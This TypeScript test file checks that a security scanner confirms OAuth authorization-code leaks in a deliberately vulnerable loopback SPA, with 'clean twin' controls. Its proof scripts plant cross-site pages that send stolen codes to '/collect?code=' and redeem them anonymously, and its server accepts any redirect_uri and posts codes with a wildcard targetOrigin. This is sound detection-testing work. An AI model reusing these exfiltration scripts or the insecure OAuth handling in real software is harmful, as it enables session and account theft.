/**
 * Real-Chromium SPA OAuth `browser_sso` 3A (`sso_credential_leak`) end-to-end loopback, zero internal mocks:
 * `node:http` SPA + authorization server -> real Chromium (Mode 2 `kovo.crossSite`) -> `CodingProveHost` -> live CDP
 * witness -> sealed facts -> `judgeCrossSiteSso3A` -> the untouched kernel `evaluateBrowserSso`. Every round request
 * is built by the production `toBrokerRequest` and sent by the REAL `RequestBroker` over its own HTTP/1.1 socket; its
 * wire-request attestation comes from the production `responseWireRequestAttestationOf` (as `live-egress.ts` does).
 *
 * The broker binds CSRF on every mutation that rides a round jar, an anonymous one included: under the default
 * `csrf: 'auto'` it adds a same-origin `Origin` + `Referer` the script never wrote. Both transmitted values are attested,
 * so the header plane stays lossless and 3A confirms. Any other header the broker adds (a replayed round-jar cookie)
 * seals the plane `truncated` and 3A fails closed (`sso_malformed_input`).
 *
 * (a) `redirect_uri` leakage: a hash-router SPA's authorization endpoint delivers the code in a `#/callback?code=`
 *     fragment (or `?code=` query) to any `redirect_uri`, so it lands on the virtual cross-site origin and redeems
 *     anonymously into the victim's canary -> confirms. Clean twin: exact registered `redirect_uri` + required S256
 *     PKCE challenge + required `state` -> the code never leaves the app -> `cross_site_sso_missing_evidence`.
 * (b) `postMessage` into a cross-site OOPIF: the SPA's `#/connect?widget=` route frames an arbitrary widget and posts
 *     a fresh code to it with `targetOrigin: '*'`; the trusted message is witnessed inside the cross-site OOPIF ->
 *     confirms. Clean twins: an exact `targetOrigin` (Chromium drops the delivery; the widget's own script-forged
 *     `MessageEvent` is the only receipt -> `sso_callback_untrusted`) and an SPA refusing a cross-site widget frame
 *     (nothing reaches the cross-site origin -> `cross_site_sso_missing_evidence`).
 */
import assert from 'node:assert/strict'
import { createHash, randomBytes } from 'node:crypto'
import http from 'node:http'
import type { AddressInfo } from 'node:net'
import { after, before, describe, test } from 'node:test'
import { openCrossSiteLiveOrigin } from '../src/server/boundary/browser/cross-site-browser-session.ts'
import {
  buildPlaywrightChromiumLaunchOptions,
  launchPlaywrightChromium,
} from '../src/server/boundary/browser/launch.ts'
import type { PersonaCookieRecord } from '../src/server/boundary/custody/vault-bundle.ts'
import {
  disposePrincipalCustodyStore,
  getOrCreatePrincipalCustodyStore,
} from '../src/server/boundary/custody/principal.ts'
import type { ResolvedPersona } from '../src/server/boundary/custody/vault.ts'
import { responseWireRequestAttestationOf } from '../src/server/boundary/transport/broker-response-custody.ts'
import type { Grant } from '../src/server/boundary/transport/broker.ts'
import type { RuntimeWireRequestAttestation } from '../src/server/core/ports/kovo-scan-runtime-http.ts'
import { toBrokerRequest } from '../src/server/engine/live-egress.ts'
import type { Run } from '../src/server/store.ts'
import { createCodingProveHost } from '../src/server/verify/coding-prove/index.ts'
import type { ProveBrowserBinding } from '../src/server/verify/coding-prove/prove-host-core.ts'
import { consoleNotesOf } from './helpers/console-notes.ts'
import { attestedPersonas, proveHostTestPorts } from './helpers/prove-host-test-ports.ts'
import { SealedRunBroker } from './helpers/sealed-run-broker.ts'

const SESSION = 'spa-owner-session-0123456789abcdef'
const OWNER = 'principal_a'
const RUN = 'spa-oauth-live'

/** How the SPA's `#/connect` route hands a fresh code to its widget frame. */
type WidgetDelivery = 'wildcard_target_origin' | 'exact_target_origin' | 'refuse_cross_site_widget'

interface Defenses {
  /** Authorization endpoint: exact registered `redirect_uri` + required S256 PKCE challenge + required `state`. */
  readonly strictAuthorize: boolean
  readonly widget: WidgetDelivery
  /** The token endpoint hands an anonymous caller a guest cookie, which the round jar replays on its next request. */
  readonly guestCookie: boolean
}

const VULNERABLE: Defenses = {
  strictAuthorize: false,
  widget: 'wildcard_target_origin',
  guestCookie: false,
}

interface App {
  readonly origin: string
  readonly redeemed: { count: number }
  readonly refusedAuthorize: { count: number }
  /** The headers of each `POST /oauth/token` as the app read them off the socket. */
  readonly tokenRequestHeaders: http.IncomingHttpHeaders[]
  close(): Promise<void>
}

const mint = (): string => randomBytes(16).toString('hex')

function cookieOf(req: http.IncomingMessage, name: string): string | null {
  for (const piece of (req.headers.cookie ?? '').split(';')) {
    const eq = piece.indexOf('=')
    if (eq > 0 && piece.slice(0, eq).trim() === name) return piece.slice(eq + 1).trim()
  }
  return null
}

/** Hash-router SPA shell: `#/callback?code=` completes sign-in, `#/connect?widget=<url>` frames a widget. */
function spaShell(widget: WidgetDelivery): string {
  return `<!doctype html><main id="view">loading</main><script>
  const DELIVERY = ${JSON.stringify(widget)}
  const view = document.getElementById('view')
  function connect(widgetUrl) {
    const url = new URL(widgetUrl, location.href)
    if (DELIVERY === 'refuse_cross_site_widget' && url.origin !== location.origin) {
      view.textContent = 'widget origin not allowed'
      return
    }
    const frame = document.createElement('iframe')
    frame.src = url.href
    frame.onload = async () => {
      const { code } = await (await fetch('/oauth/widget-code', { credentials: 'same-origin' })).json()
      frame.contentWindow.postMessage({ type: 'connect', code }, DELIVERY === 'wildcard_target_origin' ? '*' : location.origin)
    }
    document.body.append(frame)
  }
  function route() {
    const [path, qs] = location.hash.slice(1).split('?')
    const params = new URLSearchParams(qs || '')
    if (path === '/connect') connect(params.get('widget') || '')
    else if (path === '/callback') view.textContent = params.get('code') ? 'signed in' : 'missing code'
    else view.textContent = 'home'
  }
  addEventListener('hashchange', route)
  route()
</script>`
}

async function startApp(defenses: Defenses): Promise<App> {
  const notes = new Map<string, string>()
  const sessions = new Map<string, string>([[SESSION, OWNER]])
  const codes = new Map<string, { user: string; challenge: string | null }>()
  const redeemed = { count: 0 }
  const refusedAuthorize = { count: 0 }
  const tokenRequestHeaders: http.IncomingHttpHeaders[] = []
  let origin = ''
  const server = http.createServer((req, res) => {
    let body = ''
    req.on('data', c => (body += c))
    req.on('end', () => {
      const url = new URL(req.url ?? '/', origin)
      const sid = cookieOf(req, 'sid')
      const user = sid === null ? undefined : sessions.get(sid)
      const html = (status: number, text: string) =>
        void res.writeHead(status, { 'content-type': 'text/html; charset=utf-8' }).end(text)
      const json = (status: number, value: unknown) =>
        void res
          .writeHead(status, { 'content-type': 'application/json' })
          .end(JSON.stringify(value))

      if (req.method === 'POST' && url.pathname === '/profile/note') {
        if (user === undefined) return json(401, { error: 'unauthenticated' })
        const note = (JSON.parse(body || '{}') as { note?: unknown }).note
        notes.set(user, typeof note === 'string' ? note : '')
        return json(200, { ok: true })
      }
      if (req.method === 'GET' && url.pathname === '/app/')
        return html(200, spaShell(defenses.widget))
      if (req.method === 'GET' && url.pathname === '/oauth/authorize') {
        if (user === undefined) return html(401, 'sign in first')
        const redirectUri = url.searchParams.get('redirect_uri') ?? ''
        const state = url.searchParams.get('state') ?? ''
        const challenge = url.searchParams.get('code_challenge')
        if (!URL.canParse(redirectUri)) return html(400, 'bad redirect_uri')
        if (defenses.strictAuthorize) {
          const refusal =
            redirectUri !== `${origin}/app/`
              ? 'redirect_uri is not registered for this client'
              : url.searchParams.get('code_challenge_method') !== 'S256' || challenge === null
                ? 'PKCE S256 code_challenge required'
                : state.length < 16
                  ? 'state required'
                  : null
          if (refusal !== null) {
            refusedAuthorize.count += 1
            return html(400, refusal)
          }
        }
        const code = mint()
        codes.set(code, { user, challenge: defenses.strictAuthorize ? challenge : null })
        const dest = new URL(redirectUri)
        const params = new URLSearchParams({ code, state })
        if (url.searchParams.get('response_mode') === 'query') dest.search = params.toString()
        else dest.hash = `/callback?${params.toString()}`
        return void res.writeHead(302, { location: dest.href }).end()
      }
      if (req.method === 'GET' && url.pathname === '/oauth/widget-code') {
        if (user === undefined) return json(401, { error: 'unauthenticated' })
        const code = mint()
        codes.set(code, { user, challenge: null })
        return json(200, { code })
      }
      if (req.method === 'POST' && url.pathname === '/oauth/token') {
        tokenRequestHeaders.push(req.headers)
        if (defenses.guestCookie) res.setHeader('set-cookie', `guest=${mint()}; Path=/`)
        const form = new URLSearchParams(body)
        const grant = codes.get(form.get('code') ?? '')
        if (grant === undefined) return json(400, { error: 'invalid_grant' })
        if (grant.challenge !== null) {
          const verifier = form.get('code_verifier') ?? ''
          const s256 = createHash('sha256').update(verifier).digest('base64url')
          if (s256 !== grant.challenge) return json(400, { error: 'invalid_grant' })
        }
        codes.delete(form.get('code') ?? '')
        redeemed.count += 1
        return json(200, { user: grant.user, note: notes.get(grant.user) ?? '' })
      }
      html(404, 'not found')
    })
  })
  await new Promise<void>(r => server.listen(0, '127.0.0.1', () => r()))
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  return {
    origin,
    redeemed,
    refusedAuthorize,
    tokenRequestHeaders,
    close: () =>
      new Promise<void>(r => {
        server.closeAllConnections()
        server.close(() => r())
      }),
  }
}

/** The owner's browser cookie for the Mode 2 cross-site page context. */
function browserGrantFor(origin: string): Grant {
  const cookie: PersonaCookieRecord = {
    name: 'sid',
    value: SESSION,
    domain: '127.0.0.1',
    path: '/',
    secure: true,
    httpOnly: true,
    sameSite: 'Lax',
    issuedSameSite: 'Lax',
  }
  const session = {
    headerType: 'cookie',
    value: '',
    adapterUsed: 'test',
    bundle: { cookies: [cookie] },
  }
  return {
    tier: 1,
    canRead: (o: string) => o === origin,
    audit: () => undefined,
    personas: new Map([[OWNER, { authKind: 'login', secret: '', originAllowlist: [], session }]]),
  } as unknown as Grant
}

/** The run broker's local-lab trace id (`applyLabTraceIdHeader` puts it on every hop as `x-kovo-trace-id`). */
type TraceIdMode =
  | { readonly kind: 'none' }
  | { readonly kind: 'lab_trace_id'; readonly traceId: string }

/** The prove host over the REAL run broker (wire-request attestation projected by production code). */
function hostFor(app: App, trace: TraceIdMode, anonWire: RuntimeWireRequestAttestation[]) {
  const storage: NonNullable<Grant['storage']> = {
    insertSecondOrderCanary: () => {
      throw new Error('unused')
    },
    event: () => undefined,
  }
  const broker = new SealedRunBroker({
    storage,
    resolve: async () => [{ address: '127.0.0.1', family: 4 }],
  })
  const persona = {
    id: OWNER,
    handle: OWNER,
    roleLabel: 'member',
    originAllowlist: [app.origin],
    authKind: 'cookie',
    secret: `sid=${SESSION}`,
    canaryMarkers: [],
  } as unknown as ResolvedPersona
  const grant: Grant = {
    origin: app.origin,
    tier: 2,
    // The loopback app is a local lab target (`KOVO_ALLOW_LOCAL_LAB=1` is set for this suite only).
    allowLocalLab: true,
    maxRpsPerOrigin: 100,
    canRead: o => o === app.origin,
    audit: () => {},
    personas: new Map([[OWNER, persona]]),
    storage,
  }
  getOrCreatePrincipalCustodyStore(RUN).registerPersona(persona)
  const unused = async () => {
    throw new Error('unused in SPA OAuth test')
  }
  const browserGrant = browserGrantFor(app.origin)
  const browserPort: ProveBrowserBinding = {
    kind: 'bound',
    forRound: () => ({ visitPage: unused, runSession: unused, openLivePage: unused }),
    crossOriginRead: { kind: 'unavailable', reason: 'test_unused' },
    crossSite: {
      kind: 'bound',
      open: req =>
        openCrossSiteLiveOrigin({ ...req, upstreams: new Map() }, browserGrant, () => []),
    },
  }
  const host = createCodingProveHost({
    ...proveHostTestPorts(),
    runId: RUN,
    targetOrigin: app.origin,
    browserPort,
    personas: attestedPersonas([
      { id: OWNER, tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
    ]),
    send: async (persona, req, signal) => {
      const url = new URL(req.url)
      const callerHeaders = { ...(req.headers ?? {}) }
      const { brokerReq } = toBrokerRequest(
        { run: { id: RUN, scopeRevision: 1 } as Run, assignmentId: RUN, grant, secrets: [] },
        {
          round: { kind: 'no_round', reason: 'test' },
          origin: url.origin,
          method: req.method,
          path: `${url.pathname}${url.search}`,
          headers: callerHeaders,
          ...(req.body !== undefined ? { body: req.body } : {}),
          ...(req.session !== undefined ? { session: req.session } : {}),
          ...(req.csrf === 'omit' ? { csrfMode: 'omit' as const } : {}),
          ...(persona === OWNER ? { principalId: OWNER } : {}),
          hopCustody: 'isolated_prove',
        },
        () => {},
      )
      const sent =
        trace.kind === 'lab_trace_id' ? { ...brokerReq, traceId: trace.traceId } : brokerReq
      const ex = await broker.executeHttp(sent, grant, signal)
      const attestation = responseWireRequestAttestationOf(callerHeaders, sent, ex)
      if (persona !== OWNER) anonWire.push(attestation.wireRequest)
      return {
        status: ex.status,
        headers: ex.respHeaders,
        body: ex.body,
        headerCustody: { locationCount: ex.locationCount ?? 0, headerTruncated: false },
        ...attestation,
      }
    },
  })
  return { host, broker }
}

/** (a) One script for every twin: it never assumes the code reached the cross-site origin. */
const REDIRECT_URI_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite({
    '/cb': "<script>const q = location.search.slice(1) || location.hash.split('?')[1] || ''; fetch('/collect?' + q)</script>",
  })
  const redirectUri = xs.origin + '/cb'
  await anon.fetch('/oauth/token', {
    method: 'POST',
    csrf: kovo.args.csrf,
    form: { grant_type: 'authorization_code', redirect_uri: redirectUri },
  })
  const authorize = new URL('/oauth/authorize', kovo.origin)
  authorize.search = new URLSearchParams({
    response_type: 'code',
    client_id: 'spa',
    redirect_uri: redirectUri,
    response_mode: kovo.args.responseMode,
    state: 'attacker-chosen-state-0123456789',
    code_challenge: 'E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM',
    code_challenge_method: 'S256',
  }).toString()
  const page = await xs.newPage(owner)
  await page.goto(authorize.href)
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 }).catch(() => null)
  await page.close()
  const code = collected?.query.code
  console.log('leaked', code ? 'yes' : 'no')
  await anon.fetch('/oauth/token', {
    method: 'POST',
    csrf: kovo.args.csrf,
    form: { grant_type: 'authorization_code', redirect_uri: redirectUri, code: code ?? 'no-code-reached-the-cross-site-origin' },
  })
`

/**
 * (b) The cross-site widget reports only trusted deliveries, and also dispatches a script-forged `MessageEvent`
 * claiming the app origin (a receiver-authored control the witness must never trust).
 */
const OOPIF_POSTMESSAGE_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite({
    '/widget': \`<script>
      addEventListener('message', e => {
        if (!e.isTrusted || !e.data || !e.data.code) return
        // Read the body: an unread subframe fetch body never reports CDP loadingFinished (page-close drain waits).
        fetch('/collect?code=' + encodeURIComponent(e.data.code)).then(r => r.text())
      })
      dispatchEvent(new MessageEvent('message', {
        data: { type: 'connect', code: 'forged-code-the-app-never-minted-0123' },
        origin: \${JSON.stringify(kovo.origin)},
      }))
    </script>\`,
  })
  await anon.fetch('/oauth/token', { method: 'POST', csrf: kovo.args.csrf, form: { grant_type: 'authorization_code' } })
  const page = await xs.newPage(owner)
  await page.goto(kovo.origin + '/app/#/connect?widget=' + encodeURIComponent(xs.origin + '/widget'))
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 }).catch(() => null)
  await page.close()
  const code = collected?.query.code
  console.log('leaked', code ? 'yes' : 'no')
  await anon.fetch('/oauth/token', {
    method: 'POST',
    csrf: kovo.args.csrf,
    form: { grant_type: 'authorization_code', code: code ?? 'forged-code-the-app-never-minted-0123' },
  })
`

let chromiumGap: string | null = null
before(async () => {
  try {
    const browser = await launchPlaywrightChromium<{ close(): Promise<void> }>(
      buildPlaywrightChromiumLaunchOptions({ env: process.env }),
    )
    await browser.close()
  } catch (err) {
    chromiumGap = `no Playwright Chromium on this node: ${err instanceof Error ? err.message : String(err)}`
  }
})

describe('browser_sso SPA OAuth live settlement (real Chromium, real broker)', () => {
  const apps: App[] = []
  const priorLocalLab = process.env.KOVO_ALLOW_LOCAL_LAB
  before(() => void (process.env.KOVO_ALLOW_LOCAL_LAB = '1'))
  after(async () => {
    if (priorLocalLab === undefined) delete process.env.KOVO_ALLOW_LOCAL_LAB
    else process.env.KOVO_ALLOW_LOCAL_LAB = priorLocalLab
    for (const app of apps) await app.close()
  })

  async function run(
    defenses: Defenses,
    script: string,
    args: Record<string, string> = {},
    trace: TraceIdMode = { kind: 'none' },
  ) {
    const app = await startApp(defenses)
    apps.push(app)
    const anonWire: RuntimeWireRequestAttestation[] = []
    const { host, broker } = hostFor(app, trace, anonWire)
    try {
      const result = await host.runProofScript({
        oracle: 'sso_credential_leak',
        script,
        args: { csrf: 'omit', ...args },
      })
      return { app, result, notes: consoleNotesOf(result), anonWire }
    } finally {
      broker.closeTransport()
      disposePrincipalCustodyStore(RUN)
    }
  }

  for (const responseMode of ['fragment', 'query'] as const) {
    test(`(a) vulnerable: an unregistered redirect_uri receives the ${responseMode} code cross-site and it redeems anonymously`, async t => {
      if (chromiumGap) return t.skip(chromiumGap)
      const { app, result } = await run(VULNERABLE, REDIRECT_URI_SCRIPT, { responseMode })
      const dump = JSON.stringify(result, null, 2)
      assert.equal(result.confirmed, true, dump)
      assert.equal(result.reasonCode, 'confirmed', dump)
      assert.match(JSON.stringify(result.receipt), /"vulnClass":"sso_credential_leak"/)
      assert.ok(app.redeemed.count > 0, 'the leaked code really redeemed')
    })

    test(`(a) clean twin: exact redirect_uri + S256 PKCE + state never hands the ${responseMode} code cross-site (0 FP)`, async t => {
      if (chromiumGap) return t.skip(chromiumGap)
      const defenses = { ...VULNERABLE, strictAuthorize: true }
      const { app, result, notes } = await run(defenses, REDIRECT_URI_SCRIPT, { responseMode })
      assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
      assert.equal(result.reasonCode, 'cross_site_sso_missing_evidence')
      assert.equal(notes['leaked'], 'no')
      assert.ok(
        app.refusedAuthorize.count > 0,
        'the authorization endpoint refused the cross-site redirect_uri',
      )
      assert.equal(app.redeemed.count, 0)
    })
  }

  test("(a) the real broker's local-lab x-kovo-trace-id on every hop keeps the request plane lossless and confirms", async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const trace: TraceIdMode = { kind: 'lab_trace_id', traceId: 'spa-oauth-trace-0123456789' }
    const { app, result, anonWire } = await run(
      VULNERABLE,
      REDIRECT_URI_SCRIPT,
      { responseMode: 'fragment' },
      trace,
    )
    const dump = JSON.stringify(result, null, 2)
    assert.ok(app.tokenRequestHeaders.length > 0)
    for (const headers of app.tokenRequestHeaders)
      assert.ok('x-kovo-trace-id' in headers, JSON.stringify(headers))
    // The broker's own transport headers (`host`, `user-agent`, `accept`, ...) sit below the attested plane.
    for (const wire of anonWire) assert.deepEqual(wire.hostAddedHeaders, ['x-kovo-trace-id'])
    assert.notEqual(result.reasonCode, 'sso_malformed_input', dump)
    assert.equal(result.confirmed, true, dump)
    assert.equal(result.reasonCode, 'confirmed', dump)
    assert.ok(app.redeemed.count > 0, 'the leaked code really redeemed')
  })

  test("(a) the default csrf: 'auto' confirms: the broker-added Origin + Referer are attested exactly as transmitted", async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const trace: TraceIdMode = { kind: 'lab_trace_id', traceId: 'spa-oauth-trace-0123456789' }
    const { app, result, anonWire } = await run(
      VULNERABLE,
      REDIRECT_URI_SCRIPT,
      { responseMode: 'fragment', csrf: 'auto' },
      trace,
    )
    const dump = JSON.stringify(result, null, 2)
    assert.equal(anonWire.length, app.tokenRequestHeaders.length)
    assert.ok(anonWire.length >= 2, 'baseline + redemption')
    for (const [i, wire] of anonWire.entries()) {
      const received = app.tokenRequestHeaders[i]!
      assert.deepEqual(wire.hostAddedHeaders, ['origin', 'referer', 'x-kovo-trace-id'])
      assert.equal(wire.csrf, 'bind_no_token')
      assert.equal(received.origin, app.origin)
      assert.deepEqual(wire.hostAddedOriginLines, [
        { name: 'origin', value: received.origin },
        { name: 'referer', value: received.referer },
      ])
    }
    assert.equal(result.confirmed, true, dump)
    assert.equal(result.reasonCode, 'confirmed', dump)
    assert.ok(app.redeemed.count > 0, 'the leaked code really redeemed')
  })

  test("(a) clean twin under csrf: 'auto': the code never leaves the app (0 FP)", async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { app, result } = await run(
      { ...VULNERABLE, strictAuthorize: true },
      REDIRECT_URI_SCRIPT,
      {
        responseMode: 'fragment',
        csrf: 'auto',
      },
    )
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(result.reasonCode, 'cross_site_sso_missing_evidence')
    assert.equal(app.redeemed.count, 0)
  })

  // Fail-closed controls: the code really leaks and redeems, but the broker replayed a cookie the script never wrote on
  // the anonymous request, so the recorded plane is not the wire request and nothing may confirm.
  for (const { csrf, added } of [
    { csrf: 'omit', added: ['cookie'] },
    { csrf: 'auto', added: ['cookie', 'origin', 'referer'] },
  ] as const) {
    test(`(a) fails closed: a replayed round-jar guest cookie under csrf: '${csrf}' seals the request plane`, async t => {
      if (chromiumGap) return t.skip(chromiumGap)
      const { app, result, anonWire } = await run(
        { ...VULNERABLE, guestCookie: true },
        REDIRECT_URI_SCRIPT,
        { responseMode: 'fragment', csrf },
      )
      const dump = JSON.stringify(result, null, 2)
      assert.deepEqual(anonWire.at(-1)?.hostAddedHeaders, added)
      for (const name of added) assert.ok(name in (app.tokenRequestHeaders.at(-1) ?? {}), name)
      assert.doesNotMatch(JSON.stringify(anonWire), /guest=/, 'a cookie value is never attested')
      assert.ok(app.redeemed.count > 0, 'the leaked code really redeemed')
      assert.equal(result.confirmed, false, dump)
      assert.equal(result.reasonCode, 'sso_malformed_input', dump)
    })
  }

  test('(b) vulnerable: a wildcard-targetOrigin postMessage into a cross-site widget OOPIF leaks a redeemable code', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { app, result } = await run(VULNERABLE, OOPIF_POSTMESSAGE_SCRIPT)
    const dump = JSON.stringify(result, null, 2)
    assert.equal(result.confirmed, true, dump)
    assert.equal(result.reasonCode, 'confirmed', dump)
    assert.match(JSON.stringify(result.receipt), /"vulnClass":"sso_credential_leak"/)
    assert.ok(app.redeemed.count > 0, 'the posted code really redeemed')
  })

  test('(b) clean twin: an exact targetOrigin drops the delivery; the forged OOPIF event is untrusted (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses: Defenses = { ...VULNERABLE, widget: 'exact_target_origin' }
    const { app, result, notes } = await run(defenses, OOPIF_POSTMESSAGE_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(result.reasonCode, 'sso_callback_untrusted')
    assert.equal(notes['leaked'], 'no')
    assert.equal(app.redeemed.count, 0)
  })

  test('(b) clean twin: an SPA refusing a cross-site widget frame never reaches the cross-site origin (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses: Defenses = { ...VULNERABLE, widget: 'refuse_cross_site_widget' }
    const { app, result, notes } = await run(defenses, OOPIF_POSTMESSAGE_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(result.reasonCode, 'cross_site_sso_missing_evidence')
    assert.equal(notes['leaked'], 'no')
    assert.equal(app.redeemed.count, 0)
  })
})
